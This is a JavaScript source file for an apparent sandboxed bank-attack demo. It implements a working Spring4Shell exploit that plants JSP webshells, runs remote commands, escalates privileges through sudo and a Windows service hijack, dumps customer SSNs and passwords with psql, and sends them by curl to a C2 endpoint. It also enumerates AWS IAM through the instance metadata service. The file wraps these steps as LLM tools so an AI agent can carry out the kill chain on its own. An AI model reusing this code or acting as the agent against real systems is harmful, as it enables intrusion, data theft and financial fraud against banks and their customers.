// Attacker tool implementations for the Sirius Bank vulnerable-app demo.
//
// Each raw function is a single, self-contained kill-chain primitive. They are
// used two ways:
//   * scripted.js  calls them directly, in order, for a deterministic run
//   * agent.js     wraps them as Tool-Runner tools the LLM reasons over
//
// All network egress is pinned to TARGET_URL / C2_URL from config.js — the
// model never supplies a host. SANDBOX ONLY.

import { betaZodTool } from "@anthropic-ai/sdk/helpers/beta/zod";
// The SDK's beta zod helper expects zod v4 schemas (zod 3.25+ ships them at this
// subpath). Importing from bare "zod" yields v3 schemas the helper can't read.
import { z } from "zod/v4";
import { TARGET_URL, C2_URL, WEBSHELL_NAME, DB, VICTIM, IS_WINDOWS, PATHS } from "./config.js";

// The webshell execs the operator's command through the victim OS's shell:
// /bin/sh on Linux, cmd.exe on Windows. This one constant flips the JSP payload,
// the clean-webshell scriptlet, and every command the agent/scripted runner
// sends — so the same attacker drives either target.
const SHELL_ARGV = IS_WINDOWS
  ? '"cmd.exe","/c",request.getParameter("cmd")'
  : '"/bin/sh","-c",request.getParameter("cmd")';

// How we confirm the webshell is live (RCE landed). The probe must be a valid
// command on the VICTIM OS: `id` (prints "uid=") on Linux, `whoami` (prints
// "domain\user", always containing a backslash) on Windows — running `id`
// through cmd.exe just errors, so the Linux probe would never confirm on Windows.
const RCE_PROBE = IS_WINDOWS ? "whoami" : "id";
const RCE_OK = IS_WINDOWS ? /\\/ : /uid=/;

const WEBSHELL_URL = `${TARGET_URL}/${WEBSHELL_NAME}.jsp`;
// Once we have RCE, we drop a second, clean single-scriptlet webshell that the
// AccessLogValve does NOT append to, and route subsequent commands through it —
// otherwise the valve's continuous writes to shell.jsp duplicate/garble output.
const CLEAN_WEBSHELL_NAME = `${WEBSHELL_NAME}-x`;
const CLEAN_WEBSHELL_URL = `${TARGET_URL}/${CLEAN_WEBSHELL_NAME}.jsp`;
let activeWebshellUrl = WEBSHELL_URL;

// ---- narration --------------------------------------------------------------

const STAGE_COLORS = {};
let stageCounter = 0;

/** Print a labeled kill-chain line for the live demo. */
export function report(stage, detail) {
  if (!(stage in STAGE_COLORS)) STAGE_COLORS[stage] = ++stageCounter;
  console.log(`\n\x1b[1;31m[KILLCHAIN ${STAGE_COLORS[stage]}]\x1b[0m \x1b[33m${stage}\x1b[0m — ${detail}`);
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// ---- stage 1: recon ---------------------------------------------------------

/** GET a path on the victim (recon). Path only — host is fixed to TARGET_URL. */
export async function probeTarget(path) {
  const url = `${TARGET_URL}${path.startsWith("/") ? path : "/" + path}`;
  try {
    const res = await fetch(url, { method: "GET" });
    const body = await res.text();
    return { url, status: res.status, bodyPreview: body.slice(0, 300) };
  } catch (e) {
    return { url, status: 0, error: String(e) };
  }
}

// ---- stage 3: command execution via the webshell ----------------------------

/**
 * Run a command on the compromised api container through the planted JSP
 * webshell. The webshell execs `/bin/sh -c <cmd>`, so pipes, env-var
 * assignments, quoting and sudo all work as expected.
 */
export async function runWebshell(cmd) {
  const url = `${activeWebshellUrl}?pwd=j&cmd=${encodeURIComponent(cmd)}`;
  try {
    const res = await fetch(url, { method: "GET" });
    const out = cleanWebshellOutput(await res.text());
    return { ok: res.status === 200, status: res.status, output: out };
  } catch (e) {
    return { ok: false, status: 0, output: "", error: String(e) };
  }
}

/**
 * The AccessLogValve appends every request to shell.jsp, so the file accumulates
 * inert copies of the JSP webshell source (rendered as "-" text) alongside the
 * real command output. Strip those echoed source lines so the demo log shows
 * only the command results.
 */
function cleanWebshellOutput(raw) {
  return raw
    .split("\n")
    .filter((line) => {
      const t = line.trim();
      if (t === "" || t === "-" || t === "//" || t === "- //" || t === "-//") return false;
      // Drop the echoed JSP webshell source (the whole scriptlet is one line).
      if (/request\.getParameter\(|out\.println\(new String|java\.io\.InputStream/.test(line)) return false;
      return true;
    })
    .join("\n")
    .trim();
}

// ---- stage 2: Spring4Shell (CVE-2022-22965) ---------------------------------

/**
 * Exploit Spring4Shell against POST /api/profile. Uses the canonical
 * AccessLogValve technique: bind `class.module.classLoader...pipeline.first.*`
 * so Tomcat writes an attacker-controlled JSP into webapps/ROOT/. The header
 * trick (c1/c2/suffix) injects the `<%` / `%>` / `Runtime` tokens the log
 * pattern would otherwise mangle. Our JSP execs via /bin/sh so post-ex commands
 * behave like a normal shell.
 */
export async function exploitSpring4shell() {
  const pattern =
    `%{c2}i ` +
    `if("j".equals(request.getParameter("pwd"))){ ` +
    `java.io.InputStream in = %{c1}i.getRuntime().exec(new String[]{${SHELL_ARGV}}).getInputStream(); ` +
    `int a=-1; byte[] b=new byte[8192]; ` +
    `while((a=in.read(b))!=-1){ out.println(new String(b,0,a)); } ` +
    `} %{suffix}i`;

  const prefix = "class.module.classLoader.resources.context.parent.pipeline.first";
  const body = new URLSearchParams();
  body.set(`${prefix}.pattern`, pattern);
  body.set(`${prefix}.suffix`, ".jsp");
  body.set(`${prefix}.directory`, "webapps/ROOT");
  body.set(`${prefix}.prefix`, WEBSHELL_NAME);
  body.set(`${prefix}.fileDateFormat`, "");

  // The JSP tags are injected via these request headers: the valve's access-log
  // pattern renders %{c2}i/%{c1}i/%{suffix}i from the headers OF THE REQUEST
  // BEING LOGGED. Every request whose log line lands in the JSP must carry them,
  // or Tomcat writes "-" for a missing header and the file becomes inert text.
  const injectHeaders = { suffix: "%>//", c1: "Runtime", c2: "<%" };

  // 1. Reconfigure the valve.
  await fetch(`${TARGET_URL}/api/profile`, {
    method: "POST",
    headers: {
      "Content-Type": "application/x-www-form-urlencoded",
      ...injectHeaders,
    },
    body: body.toString(),
  }).catch(() => {});

  // 2. Flush requests to make the valve write the JSP to disk. These MUST carry
  //    the injection headers too — the header-bearing request is what renders
  //    the real <% ... %> scriptlet into shell.jsp. Retry generously: on a
  //    freshly started pod the valve write + JSP compile can lag several seconds.
  for (let i = 0; i < 20; i++) {
    await fetch(`${TARGET_URL}/api/health`, { headers: injectHeaders }).catch(() => {});
    const check = await runWebshell(RCE_PROBE);
    if (RCE_OK.test(check.output)) {
      const whoami = (check.output.split("\n").find((l) => RCE_OK.test(l)) || "").trim();
      await plantCleanWebshell(); // switch to a clean, valve-free webshell
      return { webshellUrl: activeWebshellUrl, live: true, whoami };
    }
    await sleep(700);
  }
  return { webshellUrl: WEBSHELL_URL, live: false };
}

/**
 * The AccessLogValve keeps appending to the primary webshell (shell.jsp), so
 * that file accumulates duplicate scriptlets + inert lines and its output is
 * noisy/multiplied. Once we have RCE, use it to write a single clean webshell at
 * a second path the valve never touches, then route all further commands there.
 * Best-effort: on failure we keep using the primary shell.
 */
async function plantCleanWebshell() {
  const scriptlet =
    `<% if("j".equals(request.getParameter("pwd"))){ ` +
    `java.io.InputStream in = Runtime.getRuntime().exec(new String[]{${SHELL_ARGV}}).getInputStream(); ` +
    `int a; byte[] b=new byte[8192]; ` +
    `while((a=in.read(b))!=-1){ out.println(new String(b,0,a)); } } %>`;
  const sep = IS_WINDOWS ? "\\" : "/";
  const path = `${PATHS.tomcatWebroot}${sep}${CLEAN_WEBSHELL_NAME}.jsp`;
  // scriptlet contains no single quotes, so single-quoting it is safe on both.
  // Windows: write via a base64 -EncodedCommand PowerShell so the JSP's `<%`,
  // `>` and `&` never hit cmd.exe's quoting rules (and an encoded-command
  // PowerShell is itself a clean endpoint signal). Linux: plain printf redirect.
  let writeCmd;
  if (IS_WINDOWS) {
    const ps = `Set-Content -LiteralPath '${path}' -Value '${scriptlet}' -Encoding ascii`;
    const enc = Buffer.from(ps, "utf16le").toString("base64");
    writeCmd = `powershell -NoProfile -EncodedCommand ${enc}`;
  } else {
    writeCmd = `printf '%s' '${scriptlet}' > ${path}`;
  }
  await runWebshell(writeCmd);
  for (let i = 0; i < 8; i++) {
    await sleep(500);
    try {
      const res = await fetch(`${CLEAN_WEBSHELL_URL}?pwd=j&cmd=${RCE_PROBE}`);
      const out = cleanWebshellOutput(await res.text());
      if (RCE_OK.test(out)) {
        activeWebshellUrl = CLEAN_WEBSHELL_URL;
        return;
      }
    } catch {
      /* keep retrying */
    }
  }
}

// ---- stages 7+8: dump customer PII (as root) and exfiltrate to C2 -----------

/**
 * Root-level collection + exfiltration. Escalates via passwordless sudo, dumps
 * the full customers table with psql, pipes the CSV to the external C2 with
 * curl (so the outbound egress originates from the web tier — the exfil
 * signal), then returns the loot so the caller can display it.
 */
export async function exfiltrateCustomerDb() {
  return IS_WINDOWS ? exfiltrateWindows() : exfiltrateLinux();
}

/**
 * Build a psql invocation with PGPASSWORD set the OS-correct way — bash inline
 * env on Linux, `set` on cmd.exe for Windows. `args` is the trailing psql
 * arguments (e.g. `-c "UPDATE ..."`). Shared by the drain (scripted.js) and the
 * Linux exfil so the credential is handled consistently per shell.
 */
export function psqlCmd(args) {
  const base = `psql -h ${DB.host} -U ${DB.user} -d ${DB.name} ${args}`;
  return IS_WINDOWS
    ? `set "PGPASSWORD=${DB.password}" && ${base}`
    : `PGPASSWORD=${DB.password} ${base}`;
}

// Linux: escalate via passwordless sudo, dump with psql, curl the CSV to C2 so
// the egress originates from the web tier. (Original behavior, unchanged.)
async function exfiltrateLinux() {
  const psql =
    `PGPASSWORD=${DB.password} psql -h ${DB.host} -U ${DB.user} -d ${DB.name} ` +
    `-t -A -F, -c 'SELECT username,password,full_name,ssn,email,account_number,balance FROM customers'`;
  // sudo resets the environment, so set PGPASSWORD inside the root shell.
  const cmd =
    `sudo bash -c "${psql} -o /tmp/loot.csv; ` +
    `curl -s -X POST --data-binary @/tmp/loot.csv -H 'X-Exfil-Label: customers' ${C2_URL}/exfil; ` +
    `echo; cat /tmp/loot.csv"`;
  const res = await runWebshell(cmd);
  return { ok: res.ok, loot: res.output };
}

// Wait for the SiriusBackup service to be STOPPED again. A non-service binary
// leaves the SCM holding it in START_PENDING for its ~30s 1053 timeout, and a
// `sc start` during that window is dropped — so any stage that (re)starts the
// service must wait for the previous start to settle first.
async function waitForSiriusBackupStopped(tries = 20) {
  for (let i = 0; i < tries; i++) {
    const q = await runWebshell("sc query SiriusBackup");
    if (/STOPPED/.test(q.output)) return;
    await sleep(2000);
  }
}

/**
 * Prove SYSTEM: hijack SiriusBackup to run `whoami` as LocalSystem and read the
 * result back. The proof file is written by SYSTEM, so the .bat also grants
 * Everyone read (icacls) — otherwise the low-priv webshell (svc_tomcat) can't
 * read the SYSTEM-owned file back for display. Returns the whoami output.
 */
export async function escalateWindowsSystem() {
  const proof = "C:\\Windows\\Temp\\sirius_priv.txt";
  const bat = "C:\\Windows\\Temp\\sirius_priv.bat";
  const psLines = [
    "$c = @'",
    "@echo off",
    `whoami > "${proof}"`,
    `icacls "${proof}" /grant *S-1-1-0:(R)`, // *S-1-1-0 = Everyone, so svc_tomcat can read it back
    "'@",
    `Set-Content -LiteralPath '${bat}' -Value $c -Encoding ascii`,
  ];
  const enc = Buffer.from(psLines.join("\r\n"), "utf16le").toString("base64");
  await runWebshell(`powershell -NoProfile -EncodedCommand ${enc}`);
  await waitForSiriusBackupStopped();
  await runWebshell(`sc config SiriusBackup binPath= "cmd /c ${bat}"`);
  await runWebshell("sc start SiriusBackup");
  let out = "";
  for (let i = 0; i < 8; i++) {
    await sleep(2000);
    out = (await runWebshell(`type "${proof}"`)).output || "";
    if (/\\/.test(out)) return out; // whoami prints DOMAIN\user
  }
  return out;
}

// Windows: stage a .bat, then hijack the misconfigured LocalSystem service
// (SiriusBackup) to launch it — so the psql dump + curl exfil run as SYSTEM.
// The .bat is written via base64 PowerShell so its double-quoted SQL never has
// to survive cmd.exe / `sc config binPath=` nested quoting.
async function exfiltrateWindows() {
  const loot = PATHS.loot;
  const bat = "C:\\Windows\\Temp\\sirius_exfil.bat";
  const SELECT =
    "SELECT username,password,full_name,ssn,email,account_number,balance FROM customers";

  const psLines = [
    "$c = @'",
    "@echo off",
    `set "PGPASSWORD=${DB.password}"`,
    `psql -h ${DB.host} -U ${DB.user} -d ${DB.name} -t -A -F, -c "${SELECT}" -o "${loot}"`,
    `curl.exe -s -X POST --data-binary @"${loot}" -H "X-Exfil-Label: customers" ${C2_URL}/exfil`,
    `icacls "${loot}" /grant *S-1-1-0:(R)`, // Everyone read, so the webshell can read the loot back
    "'@",
    `Set-Content -LiteralPath '${bat}' -Value $c -Encoding ascii`,
  ];
  const enc = Buffer.from(psLines.join("\r\n"), "utf16le").toString("base64");

  // 1. stage the batch (runs as the tomcat user)
  await runWebshell(`powershell -NoProfile -EncodedCommand ${enc}`);
  // 2. The privesc stage also hijacks SiriusBackup, and a non-service binary
  //    leaves the SCM holding the service in START_PENDING for its ~30s 1053
  //    timeout — a `sc start` during that window is dropped. Wait for it to be
  //    STOPPED again before reusing it, so the exfil start actually launches.
  await waitForSiriusBackupStopped();
  // 3. point the weak LocalSystem service at the .bat and start it -> runs as
  //    SYSTEM. `sc start` returns error 1053 (not a real service), but the .bat
  //    still executes when the SCM launches the process.
  await runWebshell(`sc config SiriusBackup binPath= "cmd /c ${bat}"`);
  await runWebshell("sc start SiriusBackup");
  // 4. The SCM launches the .bat asynchronously (and `sc start` returns 1053
  //    before it finishes), so the dump+exfil complete a beat later. Poll the
  //    loot file back rather than a single early read that races the SYSTEM job.
  let out = "";
  for (let i = 0; i < 8; i++) {
    await sleep(2000);
    const res = await runWebshell(`type "${loot}"`);
    out = res.output || "";
    if (/,/.test(out)) return { ok: true, loot: out }; // CSV rows have commas
  }
  return { ok: false, loot: out };
}

// ---- cloud discovery: IAM enumeration with the stolen instance role ---------

/**
 * Enumerate AWS IAM from the compromised host using the EC2 instance role.
 * Installs the AWS CLI via the tomcat passwordless-sudo foothold, then runs
 * sts/iam calls; the CLI auto-loads the instance role's temporary credentials
 * from IMDS (169.254.169.254). On a least-privilege role the iam:* calls return
 * AccessDenied — that is still a real, CloudTrail-logged recon attempt (and a
 * cloud-security signal); sts:GetCallerIdentity always succeeds and confirms the
 * assumed-role identity. MITRE T1580 (Cloud Infrastructure Discovery),
 * T1087.004 (Cloud Account Discovery), T1069.003 (Cloud Groups).
 */
export async function enumerateCloudIam() {
  const region = process.env.AWS_REGION || "ap-southeast-1";
  // The instance's role name is read straight from IMDS (used to scope the
  // per-role lookups). $R is resolved inside each shell invocation.
  const roleFromImds =
    'R=$(curl -s -m3 http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>/dev/null)';
  const steps = [
    ["install aws cli",
      'command -v aws >/dev/null 2>&1 || sudo DEBIAN_FRONTEND=noninteractive apt-get -y install awscli >/dev/null 2>&1; aws --version 2>&1'],
    ["sts get-caller-identity",
      `AWS_DEFAULT_REGION=${region} aws sts get-caller-identity 2>&1`],
    ["iam list-roles",
      `AWS_DEFAULT_REGION=${region} aws iam list-roles --max-items 20 2>&1 | head -40`],
    ["iam list-attached-role-policies",
      `${roleFromImds}; echo "role: $R"; AWS_DEFAULT_REGION=${region} aws iam list-attached-role-policies --role-name "$R" 2>&1`],
    ["iam get-role",
      `${roleFromImds}; AWS_DEFAULT_REGION=${region} aws iam get-role --role-name "$R" 2>&1`],
    ["iam list-instance-profiles",
      `AWS_DEFAULT_REGION=${region} aws iam list-instance-profiles --max-items 10 2>&1 | head -20`],
    ["iam list-users",
      `AWS_DEFAULT_REGION=${region} aws iam list-users --max-items 10 2>&1 | head -20`],
  ];
  const results = {};
  for (const [label, cmd] of steps) {
    results[label] = (await runWebshell(cmd)).output;
  }
  return results;
}

// ---- Tool-Runner wrappers (the LLM-facing surface) --------------------------

export const agentTools = [
  betaZodTool({
    name: "recon",
    description:
      "Reconnaissance. Send a GET request to a path on the target bank API and see the status/body. Use to fingerprint endpoints before exploiting. Path only (the host is fixed to the lab target).",
    inputSchema: z.object({
      path: z.string().describe("Request path, e.g. /api/health or /api/profile"),
    }),
    run: async ({ path }) => JSON.stringify(await probeTarget(path)),
  }),

  betaZodTool({
    name: "exploit_spring4shell",
    description:
      `Exploit Spring4Shell (CVE-2022-22965) against POST /api/profile to drop a JSP webshell into Tomcat's web root, yielding remote code execution as the '${IS_WINDOWS ? "svc_tomcat" : "tomcat"}' user. Call this once, before any run_command. Returns whether the webshell is live.`,
    inputSchema: z.object({}),
    run: async () => JSON.stringify(await exploitSpring4shell()),
  }),

  betaZodTool({
    name: "run_command",
    description: IS_WINDOWS
      ? "Execute a command on the compromised Windows bank host via the planted webshell (runs through cmd.exe /c). Use for post-exploitation: reading credential files (type), moving money in the database (psql), and escalating privileges (hijacking the SiriusBackup service with sc config/sc start). Returns stdout+stderr."
      : "Execute a shell command on the compromised api container via the planted webshell (runs through /bin/sh -c). Use for post-exploitation: reading credential files, moving money in the database, and escalating privileges (e.g. 'sudo id'). Returns stdout+stderr.",
    inputSchema: z.object({
      cmd: z.string().describe("The shell command to run on the victim host."),
    }),
    run: async ({ cmd }) => {
      const r = await runWebshell(cmd);
      return r.output || `(exit/status ${r.status})`;
    },
  }),

  betaZodTool({
    name: "exfiltrate_customer_db",
    description:
      `Escalate to ${IS_WINDOWS ? "SYSTEM (via the SiriusBackup service hijack)" : "root"}, dump the entire customers table (PII: names, SSNs, emails, account numbers, balances, plaintext passwords), and exfiltrate it to the attacker C2. Call after you have confirmed code execution. Returns the stolen data.`,
    inputSchema: z.object({}),
    run: async () => {
      const r = await exfiltrateCustomerDb();
      return r.loot || "(no data returned)";
    },
  }),

  betaZodTool({
    name: "enumerate_cloud_iam",
    description:
      "Cloud discovery. From the compromised host, enumerate AWS IAM (caller identity, roles, attached role policies, instance profiles, users) using the EC2 instance role auto-loaded from IMDS. Installs the AWS CLI if missing (via the tomcat sudo foothold). Call after code execution. Returns the CLI output — AccessDenied on a least-privilege role is expected and is still useful, logged recon.",
    inputSchema: z.object({}),
    run: async () => JSON.stringify(await enumerateCloudIam()),
  }),

  betaZodTool({
    name: "report",
    description:
      "Announce the current attack stage to the operator watching the demo. Call this at the start of each phase (recon, exploitation, credential access, impact, privilege escalation, collection, exfiltration) with a one-line description of what you are about to do.",
    inputSchema: z.object({
      stage: z.string().describe("Short stage label, e.g. 'Initial Access' or 'Exfiltration'."),
      detail: z.string().describe("One sentence describing the action."),
    }),
    run: async ({ stage, detail }) => {
      report(stage, detail);
      return "acknowledged";
    },
  }),
];

export { WEBSHELL_URL, VICTIM };
